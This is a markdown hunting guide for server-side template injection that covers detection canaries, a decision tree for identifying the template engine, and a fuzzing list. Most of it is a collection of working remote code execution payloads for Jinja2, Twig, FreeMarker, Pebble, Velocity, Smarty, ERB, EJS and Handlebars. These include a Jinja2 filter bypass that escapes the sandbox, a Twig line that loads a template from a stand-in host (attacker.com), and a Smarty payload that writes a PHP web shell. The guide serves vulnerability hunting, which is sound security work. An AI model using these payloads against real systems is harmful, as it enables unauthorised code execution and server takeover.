# Hunt: Server-Side Template Injection (SSTI)

## Overview

SSTI occurs when user input is embedded directly into a template before rendering. Can escalate to full RCE.

## Detection: Identify Template Engine

### Step 1: Canary Input
Test all user-controlled inputs that appear reflected in the response:

```
{{7*7}}          → 49?
${7*7}           → 49?
<%= 7*7 %>       → 49?
#{7*7}           → 49?
{{7*'7'}}        → 7777777? (Jinja2) or 49? (Twig)
```

### Step 2: Engine Identification Decision Tree

```
Input: a{*comment*}b
  → aMORPHb? → Smarty (PHP)
  → error?

Input: {{7*'7'}}
  → 7777777? → Jinja2 (Python)
  → 49? → Twig (PHP)

Input: ${7*7}
  → 49? → Java-based (FreeMarker, Pebble, Velocity, Groovy)

Input: <%= 7*7 %>
  → 49? → ERB (Ruby) or EJS (Node.js)
```

## Engine-Specific RCE Payloads

### Jinja2 (Python / Flask / Django)

```python
# MRO traversal to subprocess
{{''.__class__.__mro__[1].__subclasses__()}}

# Find class index for subprocess.Popen
# Iterate until you find it, then:
{{''.__class__.__mro__[1].__subclasses__()[N]('id',shell=True,stdout=-1).communicate()}}

# Cleaner via config (Flask only)
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Via request object
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Shorter via lipsum (Flask)
{{lipsum.__globals__['os'].popen('id').read()}}

# Via cycler
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

**Jinja2 Filter Bypass (sandbox escape)**
```python
# If underscores blocked:
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```

### Twig (PHP)

```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

// Alternative
{{['id']|filter('system')}}

// Via source code
{{_self.env.setCache("ftp://attacker.com/exploit")}}{{_self.env.loadTemplate("shell")}}
```

### FreeMarker (Java)

```java
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}

// Alternative
<#assign classLoader=object?api.class.protectionDomain.classLoader>
<#assign clazz=classLoader.loadClass("ClassThatShouldNotBeAccessible")>
```

### Pebble (Java)

```java
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke((1).TYPE.forName('java.lang.Runtime').methods[7].invoke(null),cmd.split(' ')) %}

// Alternative
{{'freemarker.template.utility.Execute'?new()('id')}}
```

### Velocity (Java)

```java
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

### Smarty (PHP)

```php
{php}echo `id`;{/php}

// Smarty 3+
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```

### ERB (Ruby)

```ruby
<%= `id` %>
<%= system("id") %>
<%= IO.popen("id").read() %>
```

### EJS (Node.js)

```javascript
<%= process.mainModule.require('child_process').execSync('id') %>
```

### Handlebars (Node.js)

```javascript
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id').toString();"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

## Finding SSTI in the Wild

### Where to Look
- User profile fields (name, bio, greeting message)
- Email templates ("Hello {{name}}")
- Custom report generation
- Error messages containing user input
- Document/PDF generators
- Site customization (page title, footer text)
- Notification templates

### Fuzzing Approach
```bash
# SSTI fuzzing list
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
{{7*'7'}}
{{config}}
{{settings}}
{{self}}
${class.getResource("/")}
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Template expression evaluated (no exec yet) | Medium |
| Any code execution (id, whoami) | Critical |
| File read via SSTI | High-Critical |
| Reverse shell established | Critical |
